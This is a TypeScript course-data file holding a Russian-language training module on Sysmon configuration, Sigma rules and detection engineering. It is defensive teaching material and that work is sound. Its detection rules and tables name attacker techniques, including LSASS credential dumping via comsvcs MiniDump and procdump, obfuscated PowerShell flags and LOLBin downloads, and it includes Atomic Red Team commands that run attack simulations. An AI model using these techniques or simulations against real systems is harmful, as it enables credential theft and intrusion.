import type { Module } from '@/data/types';

export const m06: Module = {
  id: 'm06',
  title: 'Sysmon и Detection Engineering',
  tagline: 'Конфиг Sysmon, тюнинг шума и правила Sigma на реальные техники.',
  icon: 'Radar',
  category: 'windows',
  chapters: [
    {
      id: 'm06-ch1',
      title: 'Sysmon: что это и зачем',
      summary: 'Драйвер и служба, установка с конфигом, канал и карта событий ID 1-29.',
      blocks: [
        { type: 'p', text: '**Sysmon** — бесплатный инструмент из Sysinternals:драйвер ядра плюс служба, которые пишут высокодетализированную телеметрию в канал `Microsoft-Windows-Sysmon/Operational`. Это самый важный бесплатный источник событий для detection engineering в Windows.' },
        { type: 'cards', items: [
          { title: 'Драйвер', text: 'Телеметрия идёт из ядра через колбэки и минифильтры: события процессов, файлов и сети фиксируются до взаимодействия с диском и труднее для тампера, чем у user-mode агентов.' },
          { title: 'Служба', text: '`Sysmon64.exe` работает как сервис, хранит конфигурацию и переживает перезагрузку; смена конфига фиксируется событием 16.' },
          { title: 'Канал', text: 'События падают в Microsoft-Windows-Sysmon/Operational;ротация по размеру — настраивайте лимиты и немедленную отправку в SIEM.' },
        ] },
        { type: 'code', title: 'Установка и управление', lang: 'cmd', code: 'Sysmon64.exe -accepteula -i config.xml\nSysmon64.exe -c config.xml\nSysmon64.exe -u force\nGet-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 20' },
        { type: 'p', text: 'Каждое событие несёт общие поля: **RuleName** (имя правила конфига, породившего событие), UtcTime, ProcessGuid, ProcessId, Image, User. ProcessGuid— ключ для связывания всей жизни процесса: запуск, сеть, файлы, реестр цепляются друг к другу.' },
        { type: 'table', head: ['ID', 'Событие'], rows: [
          ['1', 'Создание процесса (CommandLine, ParentImage, хэши)'],
          ['2', 'Изменение времени создания файла (timestomp)'],
          ['3', 'Сетевое подключение процесса'],
          ['4', 'Состояние службы Sysmon'],
          ['5', 'Завершение процесса'],
          ['6', 'Загрузка драйвера'],
          ['7', 'Загрузка образа (DLL) в процесс'],
          ['8', 'CreateRemoteThread'],
          ['9', 'RawAccessRead — чтение диска в обход ФС'],
          ['10', 'ProcessAccess — открытие чужого процесса'],
          ['11', 'Создание файла'],
          ['12', 'Реестр: создание/удаление ключа или значения'],
          ['13', 'Реестр: установка значения'],
          ['14', 'Реестр: переименование'],
        ] },
        { type: 'table', head: ['ID', 'Событие'], rows: [
          ['15', 'FileCreateStreamHash — альтернативные потоки (ADS)'],
          ['16', 'Изменение конфигурации Sysmon'],
          ['17', 'Создание именованного канала'],
          ['18', 'Подключение к именованному каналу'],
          ['19', 'WMI: регистрация фильтра событий'],
          ['20', 'WMI: активность фильтра'],
          ['21', 'WMI: запись потребителя (consumer)'],
          ['22', 'DNS-запрос процесса'],
          ['23', 'Удаление файла с сохранением копии'],
          ['24', 'Изменение буфера обмена'],
          ['25', 'Подмена процесса (ProcessTampering)'],
          ['26', 'Обнаружено удаление файла (без архива)'],
          ['27', 'Блокировка исполняемого файла (FileBlockExecutable)'],
          ['28', 'Блокировка шреддинга файла (FileBlockShredding)'],
          ['29', 'Обнаружен исполняемый файл по содержимому'],
          ['255', 'Ошибка Sysmon'],
        ] },
        { type: 'p', text: 'Sysmon не заменяет EDR:он почти ничего не блокирует (блокируют только правила FileBlocking из событий 27/28,появившиеся в версии 15.0),не видит память процессов так, как Threat-Intelligence провайдер, и не даёт ответа на HTTP-уровне. Но по глубине и полноте полей он вне конкуренции среди бесплатных источников.' },
        { type: 'callout', variant: 'info', title: 'Минимальный контур', text: 'Мониторьте события 4(остановка службы) и 16(смена конфига) как тампер-сигналы, и следите за пульсом канала на SIEM:пауза в потоке Sysmon— это тоже инцидент, даже без конкретного события.' },
      ],
    },
    {
      id: 'm06-ch2',
      title: 'Конфигурация: инженерия правил',
      summary: 'Schema, условия, exclude/include, baseline SwiftOnSecurity, imphash и захват DNS.',
      blocks: [
        { type: 'p', text: 'Конфиг Sysmon— XML с указанной **schema version**. Базовая логика: по умолчанию Sysmon пишет всё; `onmatch="exclude"` вычитает шум, `onmatch="include"` инвертирует модель — пишется только совпавшее. Правила применяются по порядку, первое совпавшее выигрывает, поэтому порядок RuleGroup критичен.' },
        { type: 'code', title: 'Каркас конфига с exclude-правилом', lang: 'xml', code: '<Sysmon schemaversion="4.90">\n  <HashAlgorithms>sha256,imphash</HashAlgorithms>\n  <EventFiltering>\n    <RuleGroup name="noise" groupRelation="or">\n      <ProcessCreate onmatch="exclude">\n        <Image condition="is">C:\\Windows\\System32\\conhost.exe</Image>\n        <ParentImage condition="begin with">C:\\Program Files\\Google\\Chrome\\</ParentImage>\n      </ProcessCreate>\n    </RuleGroup>\n  </EventFiltering>\n</Sysmon>' },
        { type: 'sub', text: 'Условия (conditions)' },
        { type: 'list', items: [
          '`is`, `is not` — точное совпадение',
          '`begin with`, `end with` — префикс и суффикс пути',
          '`contains`, `contains any`, `contains all` — подстроки',
          '`less than`, `more than` — числовые поля (PID, порты)',
          '`image` — сравнение только имени образа без пути',
          '`imphash` — сравнение по import hash из поля Hashes',
        ] },
        { type: 'p', text: '**Exclude-подход** (модель SwiftOnSecurity):писать максимум, вычитать известный шум — вы ничего не теряете для неизвестного. **Include-подход** уместен для дорогих событий (10, 22)и целевых правил: пишем только то, что согласовано с детектом. Комбинация — стандарт индустрии.' },
        { type: 'code', title: 'Точечное include-правило на доступ к LSASS', lang: 'xml', code: '<ProcessAccess onmatch="include">\n  <TargetImage condition="is">C:\\Windows\\system32\\lsass.exe</TargetImage>\n  <SourceImage condition="begin with">C:\\Users\\</SourceImage>\n  <GrantedAccess condition="is">0x1010</GrantedAccess>\n</ProcessAccess>' },
        { type: 'p', text: 'Конфиг **SwiftOnSecurity (sysmon-config)** — общепринятый baseline:exclude-модель, DNS-захват, imphash,аккуратные списки шума для браузеров и обновлений. Это стартовая точка, а не финал: обязательно допиливать под свою среду и версии Sysmon.' },
        { type: 'sub', text: 'Что захватывать всегда' },
        { type: 'list', items: [
          'Хэши **SHA256 + imphash**: imphash ловит переименованные копии одного бинаря',
          'Сеть (3) и DNS (22) с процессной привязкой — основа C2-аналитики',
          'FileDelete с архивацией (23) — восстановление удалённого',
          'ProcessAccess (10) с фильтром на lsass.exe и внешние SourceImage',
          'WMI 19/20/21 — дешёвый и точный детект закрепления',
        ] },
        { type: 'callout', variant: 'warn', title: 'Цена DNS-захвата', text: 'Полный захват DNS (22) на всех хостах удваивает объём телеметрии. Фильтруйте CDN и телеметрию через длинные списки `is not` и `begin with`, но никогда не отключайте DNS целиком: t1071.004-каналы ловятся только здесь.' },
      ],
    },
    {
      id: 'm06-ch3',
      title: 'От событий к правилам Sigma',
      summary: 'Структура Sigma, mapping полей, sigma-cli и полные правила на T1055 и T1053.005.',
      blocks: [
        { type: 'p', text: '**Sigma** — открытый формат YAML-правил, независимый от SIEM:описываете лог-источник, условия детекта и теги ATT&CK, а бэкенд конвертирует в язык вашего хранилища. Это стандарт обмена детектами между командами и вендорами.' },
        { type: 'table', head: ['Поле', 'Назначение'], rows: [
          ['title / id', 'Название и стабильный UUID правила'],
          ['status', 'stable, test, experimental — зрелость'],
          ['logsource', 'category, product, service — откуда события'],
          ['detection', 'selection-блоки и condition — логика совпадения'],
          ['falsepositives', 'Честный список легитимных срабатываний'],
          ['level', 'low, medium, high, critical — приоритет алерта'],
          ['tags', 'Маппинг на MITRE ATT&CK: attack.t1055'],
        ] },
        { type: 'code', title: 'Sigma: инъекция потока в LSASS (T1055, Sysmon 8)', lang: 'yaml', code: 'title: Process Injection via CreateRemoteThread to LSASS\nid: d7e42a9c-3b1f-4e58-9c2a-6f8d0b1e4a77\nstatus: stable\ndescription: Поток, созданный в LSASS посторонним процессом.\nlogsource:\n  product: windows\n  service: sysmon\ndetection:\n  selection:\n    EventID: 8\n    TargetImage|endswith: "\\lsass.exe"\n  filter_admin_tools:\n    SourceImage|startswith: "C:\\Program Files\\Windows Defender\\"  # пример калибровки\n  condition: selection and not filter_admin_tools\ntags:\n  - attack.t1055\nlevel: critical' },
        { type: 'code', title: 'Sigma: подозрительная задача планировщика (T1053.005, Security 4698)', lang: 'yaml', code: 'title: Suspicious Scheduled Task Creation\nid: 9a1c7f2e-5d4b-4c3a-8b6e-1f2d3e4c5a6b\nstatus: test\ndescription: Задача с powershell-действием и обфускацией.\nlogsource:\n  product: windows\n  service: security\ndetection:\n  selection:\n    EventID: 4698\n    Content|contains: "powershell"\n  flags:\n    Content|contains:\n      - "-enc"\n      - "FromBase64String"\n      - "-w hidden"\n  condition: selection and flags\ntags:\n  - attack.t1053.005\nlevel: high' },
        { type: 'p', text: 'Поля в selection повторяют имена полей источника: EventID, Image, CommandLine, TargetImage, Hashes для Sysmon; EventID, TargetUserName, LogonType для Security.Модификаторы `|contains`, `|endswith`, `|re`, `|base64` едины для всех бэкендов — логика правила не привязана к синтаксису хранилища.' },
        { type: 'sub', text: 'sigma-cli' },
        { type: 'code', title: 'Валидация и конвертация правил', lang: 'cmd', code: 'pip install sigma-cli pySigma-backend-splunk pySigma-backend-lucene\nsigma check C:\\rules\\t1055_lsass.yml\nsigma convert -t splunk -p splunk C:\\rules\\t1055_lsass.yml\nsigma convert -t lucene -p lucene C:\\rules\\t1055_lsass.yml' },
        { type: 'list', items: [
          'Бэкенды pySigma: Splunk, Lucene (Elastic), KQL (Sentinel), SQL и другие',
          'Пайплайны бэкенда добавляют специфичные трансформации полей и индексов',
          'Правила храните в git-репозитории с ревью — детект это код',
        ] },
        { type: 'callout', variant: 'tip', title: 'Калибровка обязательна', text: 'Каждое правило прогоняйте на эталонных логах (Atomic Red Team) и на живой неделе трафика, фиксируйте ложные срабатывания в falsepositives.Правило без калибровки — это шум, который SOC быстро начнёт игнорировать.' },
        { type: 'p', text: 'Ведите реестр правил с тегами ATT&CK и считайте покрытие техник: у каждой T-техники из вашей модели угроз должно быть правило либо осознанное решение, что её закрывает другой контроль. Пустые ячейки матрицы — план работ.' },
      ],
    },
    {
      id: 'm06-ch4',
      title: 'Тюнинг и качество телеметрии',
      summary: 'Шум и baselining, покрытие ATT&CK, тесты Atomic Red Team и health-мониторинг.',
      blocks: [
        { type: 'p', text: 'Detection engineering— цикл, а не проект: телеметрия → измерение шума → правила → тесты → метрики → снова телеметрия. Без измерений конфиг Sysmon за квартал превращается в свалку исключений.' },
        { type: 'sub', text: 'Шум и baselining' },
        { type: 'list', items: [
          'Считайте топ ID по объёму за неделю — куда уходит трафик SIEM',
          'Стройте топ пар ParentImage → Image: так выглядят и шум, и цепочки атак',
          'Извлекайте уникальные значения ключевых полей (CommandLine системных утилит) в baseline',
          'Любое новое исключение в конфиге сопровождайте причиной и датой — иначе конфиг гниёт',
        ] },
        { type: 'code', title: 'Профиль канала Sysmon', lang: 'powershell', code: 'Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 100000 |\n  Group-Object Id | Sort-Object Count -Descending |\n  Select-Object -First 15 Name, Count | Format-Table -AutoSize' },
        { type: 'table', head: ['Источник шума', 'Метод снижения'], rows: [
          ['Sysmon 3: браузеры и обновления', 'Exclude по ParentImage и подписанным путям'],
          ['Sysmon 13: установщики и телеметрия ПО', 'Exclude по процессам-установщикам с проверкой подписи'],
          ['Sysmon 22: CDN и аналитика', 'Списки is not и begin with, но DNS не отключать'],
          ['Sysmon 11: офисные temp-движки', 'Include-подход только на исполняемые расширения'],
        ] },
        { type: 'sub', text: 'Покрытие ATT&CK' },
        { type: 'p', text: 'Матрица покрытия — таблица: техника ATT&CK ×источник (Security, Sysmon, PowerShell) ×правило. Она показывает не «что у нас есть», а **чего не хватает**: пустые ячейки превращаются в задачи на включение аудита и новые правила. Обновляйте под версию ATT&CK и реальную модель угроз.' },
        { type: 'list', items: [
          '**Atomic Red Team** — открытая библиотека тестов по номерам техник: T1055, T1053.005 и др.',
          'Перед прогона проверяйте prereqs, после — подтверждайте срабатывание ваших правил',
          'Техника, не давшая срабатывания, — это дыра в логировании, а не «правило плохое»',
          'Планируйте регулярные прогоны (раз в квартал) — среда и логи меняются',
        ] },
        { type: 'code', title: 'Тест техник через Atomic Red Team', lang: 'powershell', code: 'Install-Module -Name Invoke-AtomicRedTeam -Force\nInvoke-AtomicTest T1055 -CheckPrereqs\nInvoke-AtomicTest T1055\nInvoke-AtomicTest T1053.005' },
        { type: 'callout', variant: 'danger', title: 'Health-мониторинг телеметрии', text: 'Заведите постоянные алерты на состояние источников: Sysmon 4 и 16, System 6005/6006(служба журнала), 7034 защитных служб, Defender 5001/5007.Падение потока событий с хоста — самостоятельный инцидент: атакующий не обязан очищать журнал, достаточно «заморозить» сбор.' },
        { type: 'p', text: 'Метрики зрелости, которые стоит считать ежемесячно: доля хостов с включённой командной строкой 4688,доля хостов с актуальным Sysmon,время доставки событий в SIEM,доля правил с новыми ложными срабатываниями. Тюнинг без метрик — это мнения, а не инженерия.' },
      ],
    },
    {
      id: 'm06-ch5',
      title: 'Sysmon: конфиг с нуля',
      summary: 'Пошаговая сборка конфига на восемь ключевых ID (1,3,7,8,10,11,13,15): что каждый ловит, фрагменты правил с разбором, сводная таблица цена/шум.',
      blocks: [
        { type: 'p', text: 'Соберём рабочий конфиг по шагам для восьми самых ценных ID: 1, 3, 7, 8, 10, 11, 13, 15.Правило подхода: на каждый ID— сознательное решение «что ловим, что вычитаем, чем оплатим шумом», а не включение всего. Готовый конфиг прогоняется на тестовом хосте до раскатки (в ch4— как измерять шум).' },
        { type: 'sub', text: 'ID 1: ProcessCreate— фундамент' },
        { type: 'p', text: 'Срабатывает на КАЖДОМ создании процесса. Главные поля: CommandLine(требует включённой командной строки 4688— иначе Sysmon всё равно покажет свою), ParentImage,хэши (SHA256 + imphash при HashAlgorithms), User, Signature.Это самый объёмный источник: вычитывайте только кристально чистый шум с известными аргументами, никогда — целые категории процессов.' },
        { type: 'code', title: 'ID 1: вычитание чистого шума (модель exclude)', lang: 'xml', code: `<RuleGroup name="proc-noise" groupRelation="or">
  <ProcessCreate onmatch="exclude">
    <Image condition="is">C:\\\\Windows\\\\System32\\\\conhost.exe</Image>
    <Image condition="is">C:\\\\Windows\\\\System32\\\\wermgr.exe</Image>
    <ParentImage condition="is">C:\\\\Windows\\\\explorer.exe</ParentImage>
    <ParentImage condition="begin with">C:\\\\Program Files\\\\Google\\\\Chrome\\\\</ParentImage>
  </ProcessCreate>
</RuleGroup>` },
        { type: 'p', text: 'Что подозрительно в потоке 1(читается по ParentImage→ Image→ CommandLine):офисное приложение, породившее шелл (WINWORD.EXE→ powershell/cmd/wscript);флаги -nop -w hidden -encи iexв CommandLine;пути Temp/%APPDATA%/Public; LOLBinsс сетевыми аргументами (certutil -urlcache, mshta http, rundll32с экспортом); сервисные учётки, запускающие интерактивные процессы.' },
        { type: 'sub', text: 'ID 3: NetworkConnect— процесс ↔ соединение' },
        { type: 'p', text: 'Срабатывает на каждом исходящем/входящем TCP/UDP-соединении с привязкой к процессу: Image, ProcessGuid, DestinationIp/Hostname, DestinationPort, Initiated.В связке с ProcessGuidдаёт полный сетевой профиль каждого процесса. Шум: браузеры и обновители — вычитываются по Imageи ParentImage;телеметрия ОС — по подписанным путям.' },
        { type: 'code', title: 'ID 3: сеть — вычитаем известное, остальное пишем', lang: 'xml', code: `<RuleGroup name="net-noise" groupRelation="or">
  <NetworkConnect onmatch="exclude">
    <Image condition="begin with">C:\\\\Program Files\\\\Google\\\\Chrome\\\\</Image>
    <Image condition="begin with">C:\\\\Program Files\\\\Mozilla Firefox\\\\</Image>
    <Image condition="end with">MsMpEng.exe</Image>
    <DestinationHostname condition="end with">.windowsupdate.com</DestinationHostname>
  </NetworkConnect>
</RuleGroup>` },
        { type: 'p', text: 'Что подозрительно: соединения процессов из Temp/%APPDATA% (бинарь ещё не закрепился, но уже звонит); нестандартные порты для известных протоколов; повторяющиеся коннекты короткоживущих процессов-однодневок; DestinationIpбез резолва в известные домены при работающем ID 22.' },
        { type: 'sub', text: 'ID 7: ImageLoad— DLLв чужом процессе' },
        { type: 'p', text: 'Срабатывает при каждой загрузке DLLв процесс — самый шумный IDв Sysmon.Ценность оправдывает цену: ловит comsvcs.dllв процессе rundll32(дамп LSASSчерез MiniDump), samsrv.dllи lsasrv.dllв нетипичных процессах (работа с хэшами), неподписанные DLLв системных процессах (DLL side-loading, T1574.002).Системные загрузки вычитываются; чувствительные модули включаются точечно.' },
        { type: 'code', title: 'ID 7: шум вычитаем, чувствительные модули — точечно', lang: 'xml', code: `<RuleGroup name="imgload-noise" groupRelation="or">
  <ImageLoad onmatch="exclude">
    <Image condition="end with">chrome.exe</Image>
    <ImageLoaded condition="begin with">C:\\\\Windows\\\\WinSxS\\\\</ImageLoaded>
  </ImageLoad>
</RuleGroup>
<RuleGroup name="imgload-watch" groupRelation="or">
  <ImageLoad onmatch="include">
    <ImageLoaded condition="is">C:\\\\Windows\\\\System32\\\\comsvcs.dll</ImageLoaded>
    <ImageLoaded condition="is">C:\\\\Windows\\\\System32\\\\samcli.dll</ImageLoaded>
  </ImageLoad>
</RuleGroup>` },
        { type: 'sub', text: 'ID 8: CreateRemoteThread— дешёвый детект инъекции' },
        { type: 'p', text: 'Срабатывает при создании потока в чужом процессе через CreateRemoteThread.У легитимного ПО встречается редко (отладчики, часть антивирусов) — поэтому по умолчанию можно писать все события 8.Помните границу: инъекции через APCили секции памяти CRTне создают — их ловят ID 10и 25.' },
        { type: 'code', title: 'ID 8: включаем полностью, фильтр только по шансу', lang: 'xml', code: `<RuleGroup name="injection" groupRelation="or">
  <CreateRemoteThread onmatch="exclude">
    <SourceImage condition="is">C:\\\\Windows\\\\System32\\\\csrss.exe</SourceImage>
  </CreateRemoteThread>
</RuleGroup>` },
        { type: 'sub', text: 'ID 10: ProcessAccess— кратко (подробно в ch6)' },
        { type: 'p', text: 'Срабатывает при открытии чужого процесса с указанными правами доступа. Ключевые поля: SourceImage, TargetImage, GrantedAccess, CallTrace.Главная ценность — детект credential dumping:открытие lsass.exeпользовательским процессом. Настройка включает фильтр по целевому процессу и маскам — фрагменты EVTXи разбор GrantedAccessв ch6.' },
        { type: 'sub', text: 'ID 11: FileCreate— только исполняемое' },
        { type: 'p', text: 'Срабатывает на создании/перезаписи каждого файла — без фильтра это тонны шума от компиляторов, браузеров и офисных temp-движков. Стандарт: include-подход на исполняемые расширения и скрипты в пользовательских каталогах. В связке с ID 1и 3закрывает цепочку «скачали → запустили».' },
        { type: 'code', title: 'ID 11: include по расширениям, иначе не выжить', lang: 'xml', code: `<RuleGroup name="file-create" groupRelation="or">
  <FileCreate onmatch="include">
    <TargetFilename condition="end with">.exe</TargetFilename>
    <TargetFilename condition="end with">.dll</TargetFilename>
    <TargetFilename condition="end with">.ps1</TargetFilename>
    <TargetFilename condition="end with">.hta</TargetFilename>
    <TargetFilename condition="end with">.vbs</TargetFilename>
  </FileCreate>
</RuleGroup>` },
        { type: 'sub', text: 'ID 13: RegistryEvent (Set value)— персистентность' },
        { type: 'p', text: 'Срабатывает при установке значения реестра (создание ключей — ID 12,переименование — 14).Прицельные правила: ключи автозапуска (Run/RunOnceдля HKLMи HKCU), ImagePathслужб, COM-перехват через InprocServer32 (T1546.015).Поле TargetObjectсодержит полный путь к значению.' },
        { type: 'code', title: 'ID 13: автозапуск и перехват COM', lang: 'xml', code: `<RuleGroup name="reg-persist" groupRelation="or">
  <RegistryEvent onmatch="include">
    <TargetObject condition="begin with">HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run</TargetObject>
    <TargetObject condition="begin with">HKU\\\\*\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run</TargetObject>
    <TargetObject condition="end with">InprocServer32</TargetObject>
    <TargetObject condition="end with">ImagePath</TargetObject>
  </RegistryEvent>
</RuleGroup>` },
        { type: 'sub', text: 'ID 15: FileCreateStreamHash— альтернативные потоки' },
        { type: 'p', text: 'Срабатывает при создании файла с альтернативным потоком данных (ADS)и пишет имена и хэши всех потоков. Легитимен Zone.Identifier(метка скачивания браузером) — вычитывается. Подозрительно: собственные ADSу исполняемых файлов и скриптов — классика хранения payloadв потоке (evil.exe:pay),плюс хэши в событии сразу дают IOC.' },
        { type: 'code', title: 'ID 15: потоки у исполняемого и скриптов', lang: 'xml', code: `<RuleGroup name="ads" groupRelation="or">
  <FileCreateStreamHash onmatch="include">
    <TargetFilename condition="end with">.exe</TargetFilename>
    <TargetFilename condition="end with">.hta</TargetFilename>
    <TargetFilename condition="end with">.ps1</TargetFilename>
  </FileCreateStreamHash>
</RuleGroup>` },
        { type: 'table', head: ['ID', 'Срабатывает на', 'Что подозрительно', 'Цена шума'], rows: [
          ['1', 'каждый новый процесс', 'офис→shell, -w hidden/-enc, Temp/APPDATA, LOLBins', 'высокая (вычитать чистое)'],
          ['3', 'TCP/UDP-соединение', 'сеть из Temp-процессов, новые хосты, нестандартные порты', 'средняя (вычитать браузеры)'],
          ['7', 'загрузка DLL', 'comsvcs/samcli в нетипичных процессах, неподписанные в системных', 'самая высокая (include-подход)'],
          ['8', 'CreateRemoteThread', 'поток в lsass.exe, источник из пользовательских путей', 'низкая (редкое событие)'],
          ['10', 'OpenProcess с правами', 'доступ к lsass.exe с масками дампа (0x1010, 0x1FFFFF)', 'средняя (фильтр по цели)'],
          ['11', 'создание файла', 'exe/ps1/hta в пользовательских каталогах', 'высокая (include по расширениям)'],
          ['13', 'установка значения реестра', 'Run/RunOnce, ImagePath служб, InprocServer32', 'низкая (include-подход)'],
          ['15', 'файл с ADS', 'свои потоки у exe/hta/ps1 (Zone.Identifier вычитать)', 'низкая (редкое событие)'],
        ] },
        { type: 'sub', text: 'Сборка, проверка, раскатка' },
        { type: 'code', title: 'От конфига до телеметрии за четыре команды', lang: 'cmd', code: `:: 1) Проверка синтаксиса и схемы (ошибки покажет только при загрузке):
Sysmon64.exe -c C:\\\\configs\\\\sysmon.xml

:: 2) Установка/обновление конфига на тестовом хосте:
Sysmon64.exe -accepteula -i C:\\\\configs\\\\sysmon.xml
Sysmon64.exe -c

:: 3) Тест: сгенерируйте события (запуск процессов, сеть, ADS) и прочитайте канал:
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50 |
  Group-Object Id | Select-Object Name, Count

:: 4) Дымовой тест конфига после правки — сравните профиль ID до/после.` },
        { type: 'callout', variant: 'tip', title: 'Конфиг — это код', text: 'Храните конфиг в gitс историей правок, раскатывайте через GPO/Intune,каждое исключение сопровождайте комментарием и датой. После каждого крупного изменения — прогон Atomic Red Teamи сравнение профиля ID:рост ID 10на порядок после «безобидной» правки виден сразу.' },
      ],
    },
    {
      id: 'm06-ch6',
      title: 'Sysmon 10 и 16: ProcessAccess и размер канала',
      summary: 'Защита от credential dumping: фрагменты EVTX Sysmon 10, разбор GrantedAccess и CallTrace, три способа дампа LSASS; событие 16 и контроль ёмкости канала.',
      blocks: [
        { type: 'p', text: 'Два разных вопроса, один хост. Первый: кто открывал LSASSи с какими правами — детект credential dumping (T1003.001).Второй: жив ли Sysmonи не теряем ли мы события — контроль размера канала и конфигурации. Разберём оба на реальной форме записей.' },
        { type: 'sub', text: 'ID 10:механика ProcessAccess' },
        { type: 'p', text: 'Событие 10пишется, когда процесс открывает ДРУГОЙ процесс с запрошенными правами (OpenProcess). Sysmonлогирует и легитимные открытия — их сотни в минуту (диспетчер задач, антивирусы, службы), поэтому смысл событию придаёт комбинация: TargetImage + GrantedAccess + SourceImage + CallTrace.Фрагмент ниже — типичный дамп LSASSчерез rundll32:' },
        { type: 'code', title: 'Фрагмент EVTX: Sysmon 10 — доступ к LSASS с правами дампа', lang: 'xml', code: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>
    <EventID>10</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:41.507Z"/>
  </System>
  <EventData>
    <Data Name="RuleName">technique_id=T1003.001,technique_name=OS Credential Dumping:LSASS Memory</Data>
    <Data Name="UtcTime">2024-06-07 08:42:41.507</Data>
    <Data Name="SourceProcessGUID">{a1b2c3d4-8f21-6663-4502-000000000f00}</Data>
    <Data Name="SourceThreadId">3124</Data>
    <Data Name="SourceImage">C:\\\\Windows\\\\System32\\\\rundll32.exe</Data>
    <Data Name="TargetImage">C:\\\\Windows\\\\system32\\\\lsass.exe</Data>
    <Data Name="GrantedAccess">0x1010</Data>
    <Data Name="CallTrace">C:\\\\Windows\\\\SYSTEM32\\\\ntdll.dll+9e1a4|C:\\\\Windows\\\\System32\\\\comsvcs.dll+24ea0</Data>
    <Data Name="SourceUser">CORP\\\\svc_backup</Data>
    <Data Name="TargetUser">NT AUTHORITY\\\\SYSTEM</Data>
  </EventData>
</Event>` },
        { type: 'p', text: 'Разбор полей. RuleName— имя правила конфига, породившего событие: полезно для маршрутизации и указывает, что конфиг явно ловит T1003.001. GrantedAccess 0x1010— запрошенные права: чтение памяти процесса (0x0010 PROCESS_VM_READ)плюс запрос информации (0x1000). CallTrace— стек вызовов открывавшего потока: вызов из comsvcs.dll— прямой след MiniDump;вызов из модуля без файла на диске (unbacked)— признак инжектированного кода. SourceProcessGUIDсвязывает событие с Sysmon 1/3/11того же процесса — реконструируйте всю его жизнь.' },
        { type: 'table', head: ['Маска GrantedAccess', 'Права', 'Оценка к LSASS'], rows: [
          ['0x1010', 'QUERY_LIMITED + VM_READ', 'классика дампа (comsvcs MiniDump); часто и у легитимного AV - смотреть SourceImage'],
          ['0x1410', 'QUERY_LIMITED + VM_READ + QUERY_INFORMATION', 'то же - аналогично'],
          ['0x1FFFFF', 'PROCESS_ALL_ACCESS', 'полный контроль: procdump, Task Manager dump, и эксплойты'],
          ['0x0040', 'DUP_HANDLE', 'работа с хэндлами чужого процесса - инъекции и кража токенов'],
          ['0x0008 + 0x0020', 'VM_OPERATION + VM_WRITE', 'запись в память цели - инъекция (T1055)'],
        ] },
        { type: 'sub', text: 'Три способа дампа LSASSи что увидит Sysmon' },
        { type: 'table', head: ['Техника', 'События Sysmon', 'Что отличает'], rows: [
          ['rundll32 comsvcs.dll MiniDump', '1 (rundll32), 7 (comsvcs.dll в нём), 10 (0x1010 к lsass), 11 (файл .dmp)', 'LOLBin; CallTrace ведёт в comsvcs.dll'],
          ['procdump -ma lsass.exe', '1, 10 (0x1FFFFF), 11 (.dmp)', 'подписанный бинарник - детект по маске и цели, не по подписи'],
          ['собственный лоадер/syscalls', '10 (CallTrace из unbacked-памяти)', 'нет comsvcs в стеке; стек не из известных модулей - сильный признак'],
          ['Task Manager / Диспетчер', '10 (0x1FFFFF от taskmgr.exe)', 'легитимно, но редко - калибруется одним правилом'],
        ] },
        { type: 'code', title: 'Правило конфига: ловим цели и маски, а не всё подряд', lang: 'xml', code: `<RuleGroup name="lsass-watch" groupRelation="or">
  <ProcessAccess onmatch="include">
    <TargetImage condition="is">C:\\\\Windows\\\\system32\\\\lsass.exe</TargetImage>
    <GrantedAccess condition="is">0x1010</GrantedAccess>
  </ProcessAccess>
  <ProcessAccess onmatch="include">
    <TargetImage condition="is">C:\\\\Windows\\\\system32\\\\lsass.exe</TargetImage>
    <GrantedAccess condition="is">0x1FFFFF</GrantedAccess>
    <SourceImage condition="begin with">C:\\\\Windows\\\\system32\\\\taskmgr.exe</SourceImage>
  </ProcessAccess>
</RuleGroup>` },
        { type: 'code', title: 'Запрос: подозрительные открытия LSASS за сутки', lang: 'powershell', code: `Get-WinEvent -FilterHashtable @{
  LogName = "Microsoft-Windows-Sysmon/Operational"
  Id      = 10
  StartTime = (Get-Date).AddHours(-24)
} | ForEach-Object {
  $d = ([xml]$_.ToXml()).Event.EventData.Data
  [PSCustomObject]@{
    Time   = $_.TimeCreated
    Source = ($d | Where-Object Name -eq "SourceImage")."#text"
    Access = ($d | Where-Object Name -eq "GrantedAccess")."#text"
    Trace  = ($d | Where-Object Name -eq "CallTrace")."#text"
  }
} | Where-Object { $_.Source -notmatch "MsMpEng|svchost" } | Format-Table -Wrap` },
        { type: 'sub', text: 'ID 16:смена конфига — тампер-контур' },
        { type: 'p', text: 'Событие 16пишется при каждой загрузке/смене конфигурации Sysmon:командой Sysmon64 -c,обновлением, удалением. Легитимные смены происходят при раскатке конфига — всё остальное требует объяснения. Вместе с ID 4(остановка/старт службы) и 255(ошибки) это полный контур здоровья Sysmon.' },
        { type: 'code', title: 'Фрагмент EVTX: Sysmon 16 — смена конфигурации', lang: 'xml', code: `<EventData>
  <Data Name="UtcTime">2024-06-07 08:41:02.113</Data>
  <Data Name="Configuration">sysmon.xml</Data>
  <Data Name="ConfigurationFileHash">SHA256=E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855</Data>
  <Data Name="EventType">Config change</Data>
</EventData>` },
        { type: 'p', text: 'Правило на 16:алерт на смену конфига вне окна раскатки. Хэш конфига в событии позволяет сверить, какая версия реально работает, с версией в git:расхождение — признак подмены или ручного вмешательства.' },
        { type: 'sub', text: 'Размер: канал, переполнение и потеря событий' },
        { type: 'p', text: 'Канал Sysmonпо умолчанию небольшой: при всплеске активности (массовый запуск процессов, сканирование, ошибка конфига с включённым ID 7)очередь переполняется и события теряются молча — RecordIdв канале получает дыры. Увеличьте лимит, отключите круговую перезапись на критичных хостах и мониторьте занятость канала как метрику: канал, упирающийся в лимит, — это уже инцидент качества телеметрии.' },
        { type: 'code', title: 'Настройка размера канала Sysmon', lang: 'cmd', code: `:: Текущая конфигурация: размер, retention, режим переполнения
wevtutil gl "Microsoft-Windows-Sysmon/Operational"

:: 1 ГБ лимит + архивное поведение (не перезаписывать старое молча):
